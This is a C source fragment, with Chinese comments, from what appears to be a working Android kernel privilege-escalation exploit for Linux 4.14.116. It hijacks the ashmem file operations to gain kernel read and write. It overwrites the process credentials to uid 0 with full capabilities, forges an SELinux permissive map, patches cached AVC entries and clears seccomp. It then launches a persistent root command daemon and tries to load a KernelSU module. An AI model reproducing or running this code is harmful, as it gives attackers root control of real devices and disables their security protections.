    LOG("[*] skip trigger (stamp_ready=%d ps_ok=%d no_trigger=%d do_trig=%d phase_got=%d)",
        atomic_load(&g_stamp_ready), atomic_load(&g_ps_ok), no_trigger, do_trig, phase_got);
  }
  atomic_store(&g_scheduled, 1);

  for (int i = 0; i < 3000 && !atomic_load(&g_clean_done); i++) usleep(1000);
  LOG("[*] stamp loops=%d clean_done=%d", atomic_load(&g_stamp_loops), atomic_load(&g_clean_done));

  /* ---------- 阶段 5 判定：ashmem_misc.fops 劫持 + configfs kRead/kWrite ---------- */
  int pass = 0;
  int hfd = -1;
  int hijacked = 0, restored = 0, safe_exit = 0;
  {
    hfd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
    if (hfd >= 0) g_rwfd = hfd;
    LOG("[*] hijack: open(/dev/ashmem) fd=%d errno=%d", hfd, errno);
    if (hfd >= 0) {
      char lbuf[64];
      memset(lbuf, 0, sizeof(lbuf));
      errno = 0;
      ssize_t kr = noh_kread(hfd, (uintptr_t)(g_text + OFF_LINUX_BANNER), lbuf, 40);
      LOG("[*] kread(linux_banner) ret=%zd errno=%d str='%.32s'", kr, errno, lbuf);
      int banner_ok = (kr == 40 && strncmp(lbuf, "Linux version 4.14.116", 22) == 0);
      uint64_t cur = 0;
      errno = 0;
      ssize_t r1 = noh_kread(hfd, binwrite_target, &cur, 8);
      hijacked = (r1 == 8 && cur == (uint64_t)fake_fops);
      LOG("[*] kread(ashmem_misc.fops slot) ret=%zd errno=%d value=%016llx expect=%016zx -> %s",
          r1, errno, (unsigned long long)cur, (size_t)fake_fops, hijacked ? "HIJACKED" : "MISMATCH");
      /* 尝试用 kwrite 还原全局 fops（未劫持时 pwrite 走真 ashmem fops → EINVAL，无害）。
       * 带少量重试与读回确认（restore + readback 双重确认）。 */
      uint64_t real_fops = g_text + OFF_ASHMEM_FOPS;
      ssize_t w1 = -1, r2 = -1;
      int werr = 0;
      uint64_t back = 0;
      restored = 0;
      for (int rt = 0; rt < 4 && !restored; rt++) {
        errno = 0;
        w1 = noh_kwrite(hfd, binwrite_target, &real_fops, 8);
        werr = errno;
        back = 0;
        errno = 0;
        r2 = noh_kread(hfd, binwrite_target, &back, 8);
        restored = (r2 == 8 && back == real_fops);
        if (restored) break;
        usleep(1000);
      }
      LOG("[*] restore ashmem_misc.fops: kwrite=%zd errno=%d kread=%zd value=%016llx %s",
          w1, werr, r2, (unsigned long long)back, restored ? "RESTORED" : "NOT_CONFIRMED");
      if (hijacked) {
        uint32_t pep = 0, pep3 = 0;
        errno = 0;
        ssize_t p1 = noh_kread(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep, 4);
        int e1 = errno;
        errno = 0;
        ssize_t p2 = noh_kwrite(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep, 4);
        int e2 = errno;
        errno = 0;
        ssize_t p3 = noh_kread(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep3, 4);
        int e3 = errno;
        LOG("[*] kwrite self-test perf_event_paranoid: read=%zd/%u(e%d) write=%zd(e%d) readback=%zd/%u(e%d)",
            p1, pep, e1, p2, e2, p3, pep3, e3);
        uint64_t ic[20];
        memset(ic, 0, sizeof(ic));
        ssize_t q1 = noh_kread(hfd, (uintptr_t)(g_text + OFF_INIT_CRED), ic, sizeof(ic));
        LOG("[*] init_cred kread=%zd usage=%llu uid=%llu cap_permitted=%016llx security=%016llx user_ns=%016llx",
            q1, (unsigned long long)(ic[0] & 0xffffffffULL), (unsigned long long)((ic[0] >> 32) & 0xffffffffULL),
            (unsigned long long)ic[6], (unsigned long long)ic[15], (unsigned long long)ic[17]);
        /* ---------- 阶段 6 v10：pid=0 + cred uid/gid/euid…=0, 但 fsuid/fsgid=2000（保持对 shell 文件的 DAC 访问） ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          if (!(o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL)) return 27;
          uint64_t credp = 0;
          if (noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &credp, 8) != 8 || credp < 0xffffffc000000000ULL) return 28;
          /* task->pid = 0 */
          uint32_t zero = 0;
          if (noh_kwrite(hfd, (uintptr_t)(taskp + 0x7b0), &zero, 4) != 4) return 29;
          /* cred: uid=gid=suid=sgid=euid=egid=0, fsuid=fsgid=2000 */
          uint32_t ids[8] = {0, 0, 0, 0, 0, 0, 2000, 2000};   /* uid,gid,suid,sgid,euid,egid,fsuid,fsgid */
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x04), ids, 32) != 32) return 31;
          uint64_t z64 = 0, full = 0x7fffffffffULL;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x28), &z64, 8) != 8) return 32;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x30), &full, 8) != 8) return 33;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x38), &full, 8) != 8) return 34;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x40), &full, 8) != 8) return 35;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x48), &z64, 8) != 8) return 36;
          uid_t u = getuid(); uid_t e = geteuid(); gid_t g = getgid(); gid_t ge = getegid();
          LOG("[*] v10: uid=%u euid=%u gid=%u egid=%u", (unsigned)u, (unsigned)e, (unsigned)g, (unsigned)ge);
          if (u == 0 && e == 0) {
            uid0 = 1;
            /* 1) 用 fsuid=2000 写 /data/local/tmp 文件 */
            int pf = open("/data/local/tmp/stage6_proof.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
            int pfe = errno;
            if (pf >= 0) {
              const char *m = "uid0 fsuid2000 stage6 v10\n";
              ssize_t w = write(pf, m, strlen(m)); (void)w;
              close(pf);
            }
            struct stat st;
            int sret = stat("/data/local/tmp/stage6_proof.txt", &st);
            LOG("[*] v10: proof open=%d(e%d) stat=%d uid=%u", pf, pfe, sret, sret == 0 ? (unsigned)st.st_uid : 0u);
            /* 2) setresuid(0,0,0) 再试（此时 fsuid 也变 0）；先看它是否还 EPERM */
            errno = 0;
            long ru = syscall(SYS_setresuid, 0, 0, 0);
            int eu = errno;
            LOG("[*] v10: setresuid ret=%ld errno=%d -> uid=%u", ru, eu, (unsigned)getuid());
            if (ru != 0) {
              /* 恢复 fsuid=2000 以便继续写文件 */
              uint32_t f2000 = 2000;
              noh_kwrite(hfd, (uintptr_t)(credp + 0x1c), &f2000, 4);
              noh_kwrite(hfd, (uintptr_t)(credp + 0x20), &f2000, 4);
            }
            /* 3) 再写一个文件证明 fsuid 有效 */
            int pf2 = open("/data/local/tmp/stage6_proof2.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
            if (pf2 >= 0) { ssize_t w = write(pf2, "ok\n", 3); (void)w; close(pf2); }
            LOG("[*] v10: proof2 open=%d errno=%d", pf2, errno);

            /* ---------- v13: 能力/pid 实测探针（permissive 前；仅 STAGE6_DIAG=1 时跑） ---------- */
            if (getenv("STAGE6_DIAG")) {
              uint32_t tpid_chk = 0xdeadbeef;
              ssize_t tpr = noh_kread(hfd, (uintptr_t)(taskp + 0x7b0), &tpid_chk, 4);
              LOG("[*] v13: task+0x7b0 read=%zd value=%u(0x%x)", tpr, tpid_chk, tpid_chk);
              uint64_t cw[24]; memset(cw, 0, sizeof(cw));
              ssize_t cr = noh_kread(hfd, (uintptr_t)credp, cw, sizeof(cw));
              LOG("[*] v13: cred kread=%zd w0=%016llx w1=%016llx w2=%016llx w3=%016llx w4=%016llx",
                  cr, (unsigned long long)cw[0], (unsigned long long)cw[1], (unsigned long long)cw[2],
                  (unsigned long long)cw[3], (unsigned long long)cw[4]);
              LOG("[*] v13: cred inh=%016llx perm=%016llx eff=%016llx bset=%016llx amb=%016llx sec=%016llx userns=%016llx",
                  (unsigned long long)cw[5], (unsigned long long)cw[6], (unsigned long long)cw[7],
                  (unsigned long long)cw[8], (unsigned long long)cw[9], (unsigned long long)cw[15], (unsigned long long)cw[17]);
              errno = 0; long sg = syscall(159 /*setgroups*/, 0, NULL); int sge = errno;
              LOG("[*] v13: [pre-perm] setgroups(0,NULL) ret=%ld errno=%d", sg, sge);
              errno = 0; int c1 = chmod("/data/local/tmp", 0777); int c1e = errno;
              LOG("[*] v13: [pre-perm] chmod ret=%d errno=%d", c1, c1e);
            }

            /* ---------- 阶段 6 v11：SELinux policydb.permissive_map 热换 ---------- */
            {
              if (ru == 0) {
                uint64_t credp2 = 0;
                ssize_t rc2 = noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &credp2, 8);
                LOG("[*] v11: after setresuid cred=%016llx (read=%zd) uid=%u",
                    (unsigned long long)credp2, rc2, (unsigned)getuid());
                if (rc2 == 8 && credp2 >= 0xffffff8000000000ULL) credp = credp2;
              }
              {
                /* v14: shell 原始 cred->securebits=0x2f 含 SECURE_NOROOT(bit0)，会导致 execve 后不提升 caps；清零 */
                uint32_t zsb = 0, rsb = 0xdeadbeef;
                ssize_t wsb = noh_kwrite(hfd, (uintptr_t)(credp + 0x24), &zsb, 4);
                ssize_t rsb_r = noh_kread(hfd, (uintptr_t)(credp + 0x24), &rsb, 4);
                LOG("[*] v14: clear securebits(cred+0x24): write=%zd readback=0x%x rd=%zd",
                    wsb, rsb, rsb_r);
              }
              uintptr_t pn_addr = (uintptr_t)(g_text + OFF_POLICYDB_PERM_NODE);
              uintptr_t ph_addr = (uintptr_t)(g_text + OFF_POLICYDB_PERM_HI);
              uint64_t old_node = 0; uint32_t old_hi = 0, old_prot = 0;
              ssize_t rn = noh_kread(hfd, pn_addr, &old_node, 8);
              int rne = errno;
              ssize_t rh = noh_kread(hfd, ph_addr, &old_hi, 4);
              int rhe = errno;
              noh_kread(hfd, ph_addr + 4, &old_prot, 4);
              g_selinux_orig_node = old_node;
              g_selinux_orig_hi = old_hi;
              LOG("[*] v11: policydb.permissive_map before node=%016llx highbit=%u protect=%u (rd=%zd/e%d,%zd/e%d)",
                  (unsigned long long)old_node, old_hi, old_prot, rn, rne, rh, rhe);

              unsigned char nodes[POL_NODES * 64];
              memset(nodes, 0, sizeof(nodes));
              for (int i = 0; i < POL_NODES; i++) {
                unsigned char *np = nodes + i * 64;
                uint64_t next = (i + 1 < POL_NODES)
                    ? (uint64_t)(payload_base + POL_NODE_OFF + (uintptr_t)((i + 1) * 64)) : 0;
                memcpy(np + 0, &next, 8);
                for (int j = 0; j < 6; j++) { uint64_t fullmap = ~0ULL; memcpy(np + 8 + j * 8, &fullmap, 8); }
                uint32_t sb = (uint32_t)(i * 384);
                memcpy(np + 0x38, &sb, 4);
              }
              errno = 0;
              ssize_t wn = noh_kwrite(hfd, payload_base + POL_NODE_OFF, nodes, sizeof(nodes));
              int wne = errno;
              LOG("[*] v11: fake ebitmap nodes @%016zx write=%zd errno=%d (types 0..%d)",
                  (size_t)(payload_base + POL_NODE_OFF), wn, wne, POL_NODES * 384 - 1);

              uint64_t new_node = (uint64_t)(payload_base + POL_NODE_OFF);
              uint32_t new_hi = POL_NODES * 384 + 64;
              errno = 0;
              ssize_t w1 = noh_kwrite(hfd, pn_addr, &new_node, 8);
              int e1 = errno;
              errno = 0;
              ssize_t w2 = noh_kwrite(hfd, ph_addr, &new_hi, 4);
              int e2 = errno;
              uint64_t rn2 = 0; uint32_t rh2 = 0;
              ssize_t rr1 = noh_kread(hfd, pn_addr, &rn2, 8);
              int rr1e = errno;
              ssize_t rr2 = noh_kread(hfd, ph_addr, &rh2, 4);
              int rr2e = errno;
              LOG("[*] v11: write node=%zd(e%d) hi=%zd(e%d) -> readback node=%016llx(%zd/e%d) hi=%u(%zd/e%d) %s",
                  w1, e1, w2, e2, (unsigned long long)rn2, rr1, rr1e, rh2, rr2, rr2e,
                  (rr1 == 8 && rn2 == new_node && rr2 == 4 && rh2 == new_hi) ? "PERM_ARMED" : "PERM_WRITE_FAILED");
              g_selinux_perm_armed = (rr1 == 8 && rn2 == new_node && rr2 == 4 && rh2 == new_hi) ? 1 : 0;
              noh_selinux_write_state_file();

              /* ---------- v14: 把已缓存的 AVC 节点全部标上 AVD_FLAGS_PERMISSIVE（bit0） ----------
               * 4.14 avc_lookup 0x718044：avc_cache.slots[512] @ g_text+0x030fd0b8；
               * avc_node: ssid@0 tsid@4 tclass@8 avd.allowed@0xc flags@0x1c  list.next@0x28 (node = ptr-0x28)
               * avc_denied 0x718964 先查 [avd+0x10](=node+0x1c) 的 bit0。 */
              {
                uintptr_t avc_slots = (uintptr_t)(g_text + 0x030fd0b8ULL);
                uint64_t slots[512];
                memset(slots, 0, sizeof(slots));
                ssize_t sr = noh_kread(hfd, avc_slots, slots, sizeof(slots));
                int nodes = 0, patched = 0, bad = 0, chains = 0;
                if (sr != (ssize_t)sizeof(slots)) {
                  LOG("[!] v14: avc slots kread=%zd errno=%d", sr, errno);
                } else {
                  for (int i = 0; i < 512; i++) {
                    uint64_t p = slots[i];
                    int guard = 0;
                    if (p) chains++;
                    while (p && guard++ < 2048) {
                      uint64_t node = p - 0x28;
                      unsigned char nb[0x40];
                      if (noh_kread(hfd, (uintptr_t)node, nb, sizeof(nb)) != (ssize_t)sizeof(nb)) { bad++; break; }
                      uint32_t fl = 0, nxt_lo = 0;
                      memcpy(&fl, nb + 0x1c, 4);
                      nodes++;
                      if (!(fl & 1)) {
                        uint32_t nf = fl | 1;
                        if (noh_kwrite(hfd, (uintptr_t)(node + 0x1c), &nf, 4) == 4) patched++; else bad++;
                      }
                      uint64_t nextp = 0;
                      memcpy(&nextp, nb + 0x28, 8);
                      (void)nxt_lo;
                      p = nextp;
                    }
                  }
                }
                LOG("[*] v14: avc flags patch: kread=%zd chains=%d nodes=%d patched=%d bad=%d",
                    sr, chains, nodes, patched, bad);
              }

              /* 验证：此前 shell 域被拒的接口 */
              {
                errno = 0;
                int fd = open("/sys/fs/selinux/policy", O_RDONLY | O_CLOEXEC);
                int oe = errno;
                unsigned char pb[16]; memset(pb, 0, sizeof(pb));
                ssize_t pr = (fd >= 0) ? read(fd, pb, 16) : -1;
                int re = errno;
                LOG("[*] v11 test selinux/policy: open=%d(e%d) read=%zd(e%d) magic=%02x%02x%02x%02x %02x%02x%02x%02x",
                    fd, oe, pr, re, pb[0], pb[1], pb[2], pb[3], pb[4], pb[5], pb[6], pb[7]);
                if (fd >= 0) close(fd);
              }
              {
                errno = 0;
                int fd = open("/proc/sys/kernel/modprobe", O_RDONLY | O_CLOEXEC);
                int oe = errno;
                char mb[64]; memset(mb, 0, sizeof(mb));
                ssize_t mr = (fd >= 0) ? read(fd, mb, sizeof(mb) - 1) : -1;
                int re = errno;
                LOG("[*] v11 test modprobe: open=%d(e%d) read=%zd(e%d) str='%.32s'", fd, oe, mr, re, mb);
                if (fd >= 0) close(fd);
              }
              {
                errno = 0;
                int fd = open("/proc/sys/kernel/core_pattern", O_WRONLY | O_CLOEXEC);
                int oe = errno;
                LOG("[*] v11 test core_pattern(O_WRONLY,不写): open=%d(e%d)", fd, oe);
                if (fd >= 0) close(fd);
              }
              {
                errno = 0;
                int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK | O_CLOEXEC);
                int oe = errno;
                char kb[128]; memset(kb, 0, sizeof(kb));
                ssize_t kr = (fd >= 0) ? read(fd, kb, sizeof(kb) - 1) : -1;
                int re = errno;
                LOG("[*] v11 test /dev/kmsg: open=%d(e%d) read=%zd(e%d)", fd, oe, kr, re);
                if (fd >= 0) close(fd);
              }
              {
                errno = 0;
                int fd = open("/proc/kallsyms", O_RDONLY | O_CLOEXEC);
                int oe = errno;
                char sb[96]; memset(sb, 0, sizeof(sb));
                ssize_t sr = (fd >= 0) ? read(fd, sb, sizeof(sb) - 1) : -1;
                int re = errno;
                LOG("[*] v11 test kallsyms: open=%d(e%d) read=%zd(e%d) first='%.48s'", fd, oe, sr, re, sb);
                if (fd >= 0) close(fd);
              }
              LOG("[*] v11: uid=%u euid=%u gid=%u egid=%u", (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(), (unsigned)getegid());

              /* ---------- v13: 能力/pid 实测探针（permissive 后） + kmsg 扫描；仅 STAGE6_DIAG=1 时跑 ---------- */
              if (getenv("STAGE6_DIAG")) {
                errno = 0; long sg2 = syscall(159 /*setgroups*/, 0, NULL); int sge2 = errno;
                LOG("[*] v13: [post-perm] setgroups(0,NULL) ret=%ld errno=%d", sg2, sge2);
                errno = 0; int c2 = chmod("/data/local/tmp", 0777); int c2e = errno;
                LOG("[*] v13: [post-perm] chmod ret=%d errno=%d", c2, c2e);
                int kfd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK | O_CLOEXEC);
                if (kfd >= 0) {
                  char *kb = malloc(16384);
                  if (kb) {
                    size_t kl = 0;
                    for (;;) {
                      ssize_t n = read(kfd, kb + kl, 16384 - 1 - kl);
                      if (n <= 0 || kl + (size_t)n >= 16384 - 1) break;
                      kl += (size_t)n;
                    }
                    kb[kl] = 0;
                    char *esc = strstr(kb, "escalation");
                    LOG("[*] v13: kmsg bytes=%zu escalation_hit=%d", kl, esc != NULL);
                    if (esc) {
                      char *ls = esc; while (ls > kb && ls[-1] != '\n') ls--;
                      char *le = strchr(esc, '\n'); if (!le) le = kb + kl;
                      char tmp[256]; size_t tn = (size_t)(le - ls); if (tn > sizeof(tmp) - 1) tn = sizeof(tmp) - 1;
                      memcpy(tmp, ls, tn); tmp[tn] = 0;
                      LOG("[*] v13: kmsg: %s", tmp);
                    }
                    free(kb);
                  }
                  close(kfd);
                } else {
                  LOG("[!] v13: /dev/kmsg open errno=%d", errno);
                }
              }

              /* ---------- v12：fork + exec 子进程测试（copy_process -> hkip_init_task 给子进程登记位图） ----------
               * 注意：app 域 seccomp 会 SIGSYS 杀未白名单 syscall（如 chmod? setgroups），NOH_APP=1 模式跳过此诊断块 */
              if (!getenv("NOH_APP")) {
                errno = 0;
                int cret = chmod("/data/local/tmp", 0777);
                int cere = errno;
                LOG("[*] v12: chmod(/data/local/tmp,0777)=%d errno=%d", cret, cere);
                errno = 0;
                pid_t ch = fork();
                if (ch == 0) {
                  char b[512]; int n = 0;
                  n += snprintf(b + n, sizeof(b) - (size_t)n,
                                "child pid=%d uid=%d euid=%d gid=%d egid=%d\n",
                                (int)getpid(), (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid());
                  int pfd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
                  char ab[64]; memset(ab, 0, sizeof(ab));
                  if (pfd >= 0) { ssize_t an = read(pfd, ab, sizeof(ab) - 1); (void)an; close(pfd); }
                  n += snprintf(b + n, sizeof(b) - (size_t)n, "attr='%s'\n", ab);
                  int mfd = open("/proc/sys/kernel/modprobe", O_RDONLY | O_CLOEXEC);
                  char mb2[64]; memset(mb2, 0, sizeof(mb2));
                  if (mfd >= 0) { ssize_t mn = read(mfd, mb2, sizeof(mb2) - 1); (void)mn; close(mfd); }
                  n += snprintf(b + n, sizeof(b) - (size_t)n, "modprobe='%s'\n", mb2);
                  int ofd = open("/data/local/tmp/root_child_out.txt", O_CREAT | O_WRONLY | O_TRUNC | O_CLOEXEC, 0666);
                  if (ofd >= 0) { ssize_t w = write(ofd, b, (size_t)n); (void)w; fsync(ofd); close(ofd); }
                  char *const av[] = {"/system/bin/sh", "-c",
                    "O=/data/local/tmp/root_child_sh.txt; { id; echo ---; grep -E '^(Uid|Gid|Groups|Cap)' /proc/self/status; echo ---; cat /proc/self/attr/current; echo SHOK; } > $O 2>&1; cat $O", NULL};
                  char *const ev[] = {"PATH=/system/bin:/system/xbin", NULL};
                  execve("/system/bin/sh", av, ev);
                  _exit(111);
                }
                int cst = -1;
                int ce = errno;
                if (ch > 0) {
                  int st = 0; pid_t wr = 0;
                  for (int i = 0; i < 500; i++) {
                    wr = waitpid(ch, &st, WNOHANG);
                    if (wr != 0) break;
                    usleep(10000);
                  }
                  if (wr == 0) { kill(ch, SIGKILL); wr = waitpid(ch, &st, 0); }
                  cst = st;
                  LOG("[*] v12 fork child=%d wait=%d status=%d exited=%d exitcode=%d sig=%d",
                      (int)ch, (int)wr, st, WIFEXITED(st), WIFEXITED(st) ? WEXITSTATUS(st) : -1,
                      WIFSIGNALED(st) ? WTERMSIG(st) : 0);
                } else {
                  LOG("[!] v12 fork failed ret=%d errno=%d", (int)ch, ce);
                }
              }
              /* ---------- v16：清掉本任务的 seccomp 过滤（app 域继承的 seccomp 会 SIGSYS 杀 mount 等） ----------
               * __secure_computing(0x25b794): task+0 = thread_info.flags(TIF_SECCOMP=bit11)，
               * task+0xa28 = seccomp.mode（2=filter），task+0xa30 = seccomp.filter */
              {
                uint64_t fl = 0; uint32_t md0 = 0xdead;
                noh_kread(hfd, (uintptr_t)taskp, &fl, 8);
                noh_kread(hfd, (uintptr_t)(taskp + 0xa28), &md0, 4);
                uint64_t fl2 = fl & ~(1ULL << 11);
                uint32_t md = 0; uint64_t filt = 0;
                noh_kwrite(hfd, (uintptr_t)taskp, &fl2, 8);
                noh_kwrite(hfd, (uintptr_t)(taskp + 0xa28), &md, 4);
                noh_kwrite(hfd, (uintptr_t)(taskp + 0xa30), &filt, 8);
                uint64_t flr = 0; uint32_t mdr = 0xdead;
                noh_kread(hfd, (uintptr_t)taskp, &flr, 8);
                noh_kread(hfd, (uintptr_t)(taskp + 0xa28), &mdr, 4);
                LOG("[*] v16: seccomp clear: flags=%016llx->%016llx mode=%u->%u", (unsigned long long)fl, (unsigned long long)flr, md0, mdr);
              }
              /* ---------- v15：启动 root 命令服务（daemon 子进程） ---------- */
              {
                errno = 0;
                pid_t dp = fork();
                if (dp == 0) {
                  if (g_logfd >= 0) close(g_logfd);
                  root_daemon_main();
                  _exit(0);
                }
                int derr = errno;
                if (dp > 0) {
                  for (int i = 0; i < 100; i++) {
                    struct stat st;
                    if (stat(ROOT_SOCK_PATH, &st) == 0) break;
                    usleep(20000);
                  }
                }
                LOG("[*] v15: root daemon pid=%d socket=%s errno=%d", (int)dp, ROOT_SOCK_PATH, derr);
              }
              ksu_try_load_module(hfd, taskp);
              LOG("[+] NOH_ROOT_READY socket=%s", ROOT_SOCK_PATH);
              LOG("[+] v11: done; keeping process alive (pid=0, payload page + hfd held)");
              for (;;) sleep(600);
            }
          }
          return 175;
        }
        pass = (banner_ok && p2 == 4 && p3 == 4 && pep3 == pep);
        if (uid0) LOG("[+] stage6: UID=0 achieved via init_cred");
      }
      /* 安全退出的判据：已确认还原；或 pread 走的是真 ashmem（r1==0）说明根本没被劫持 */
      safe_exit = restored || (r1 == 0);
      /* 注意：hfd 保持打开，绝不 lseek/close */
    } else {
      /* 打不开 /dev/ashmem：无法确认是否劫持成功；若之前刚写了 fops 则不能退出 */
      safe_exit = 1;
    }
  }
  /* 危险状态落盘标记（同 boot 不再重试）：劫持已生效但全局 fops 未确认还原，
   * 或无法确认是否劫持（!safe_exit，将保活挂起）。重启后 boot_id 变化自动失效。 */
  if ((hijacked && !restored) || !safe_exit) {
    noh_poison_mark(g_poison_path);
    LOG("[!] poison marked: %s (hijacked=%d restored=%d safe_exit=%d)",
        g_poison_path, hijacked, restored, safe_exit);
  }
  LOG("[%s] stage5 %s", pass ? "+" : "-",
      pass ? "HIT: fops hijack + configfs kRead/kWrite OK" : "FAIL");
  LOG("==== stage5 end ====");
  if (g_logfd >= 0) close(g_logfd);
  if (!safe_exit) {
    LOG("[!] hijack state unconfirmed; keeping process alive to hold payload page");
    for (;;) sleep(600);
  }
  if (g_milestone >= 11) return g_milestone;
  return pass ? 0 : 10;
}
